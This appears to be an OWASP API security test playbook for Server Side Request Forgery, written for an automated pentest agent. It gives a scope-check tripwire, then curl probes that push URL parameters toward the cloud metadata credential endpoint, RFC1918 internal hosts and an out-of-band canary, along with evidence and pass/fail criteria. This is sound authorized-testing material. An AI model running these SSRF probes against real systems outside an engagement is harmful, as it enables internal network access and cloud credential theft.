---
name: API7 — Server Side Request Forgery
item: API7
description: URL-taking params coerced to internal metadata/RFC1918 or a controlled canary — out-of-scope tripwire/SCOPE.md check runs FIRST.
agents: [pensieve-tester]
pack: owasp-api-v4
---

## Tools

curl, ffuf, jq

## Steps

HARD invariant: the out-of-scope tripwire runs FIRST. SSRF coerces the server to
make requests on your behalf, so a careless probe can reach an out-of-scope host
through the target. **SCOPE.md wins — out-of-scope adjacency is never authorized.**
Confirm every canary/callback target is in SCOPE.md before ANY probe. Metadata IP
169.254.169.254 and RFC1918 ranges are the intended SSRF internal targets, not
client domains. All traffic via the engagement proxy; placeholder targets only.

```sh
export PROXY=http://127.0.0.1:8080

# 1. OUT-OF-SCOPE TRIPWIRE — FIRST, before any SSRF probe.
#    The collaborator/canary host you will coerce the server to call MUST be an
#    engagement-controlled host listed in SCOPE.md. Abort if it is not in scope.
export CANARY="ssrf-canary.$TARGET"       # engagement-controlled; MUST be in SCOPE.md
grep -qiF "$CANARY" SCOPE.md || { echo "ABORT: $CANARY not in SCOPE.md — no adjacency"; exit 1; }
echo "tripwire OK: $CANARY is in scope"

# 2. URL-taking param -> internal metadata service (cloud credential endpoint).
curl -sS -x "$PROXY" -X POST -H "Authorization: Bearer $TOKEN_A" \
  -H 'Content-Type: application/json' \
  -d '{"image_url":"http://169.254.169.254/latest/meta-data/"}' \
  -o api7-metadata.json -w 'metadata status=%{http_code} size=%{size_download}\n' \
  "https://$TARGET/api/avatar/from-url"

# 3. URL-taking param -> RFC1918 internal host (webhook/import/preview params).
for u in "http://127.0.0.1:80/" "http://10.0.0.1/" "http://192.168.0.1/"; do
  curl -sS -x "$PROXY" -X POST -H "Authorization: Bearer $TOKEN_A" \
    -H 'Content-Type: application/json' -d "{\"webhook\":\"$u\"}" \
    -o /dev/null -w "internal $u status=%{http_code} time=%{time_total}s\n" \
    "https://$TARGET/api/webhook/test"
done

# 4. Blind SSRF — point the param at the in-scope canary and watch for a callback
#    in the canary's log (out-of-band). No response body needed to confirm.
curl -sS -x "$PROXY" -X POST -H "Authorization: Bearer $TOKEN_A" \
  -H 'Content-Type: application/json' -d "{\"import_url\":\"http://$CANARY/ssrf-probe\"}" \
  -o /dev/null -w "blind-ssrf trigger status=%{http_code}\n" \
  "https://$TARGET/api/import"
```

## Expected Evidence

The tripwire result (canary confirmed in SCOPE.md) recorded before any probe.
Saved responses for metadata/RFC1918 probes (`api7-metadata.json`) with a
status/size/latency table — a 200 with internal content, or a latency/behaviour
delta distinguishing a reachable internal host from a refused one. For blind
SSRF: the canary-side callback log entry (out-of-band evidence id). Artifacts
cite evidence-ledger ids.

## Pass/Fail

FINDING if a URL-taking parameter causes the server to fetch an internal target
(metadata credentials returned, RFC1918 host reachable via status/latency delta)
or triggers an out-of-band callback to the in-scope canary. PASS if URL inputs
are validated/allow-listed and internal/metadata/RFC1918 targets are refused with
no callback. File per templates/FINDING.md.
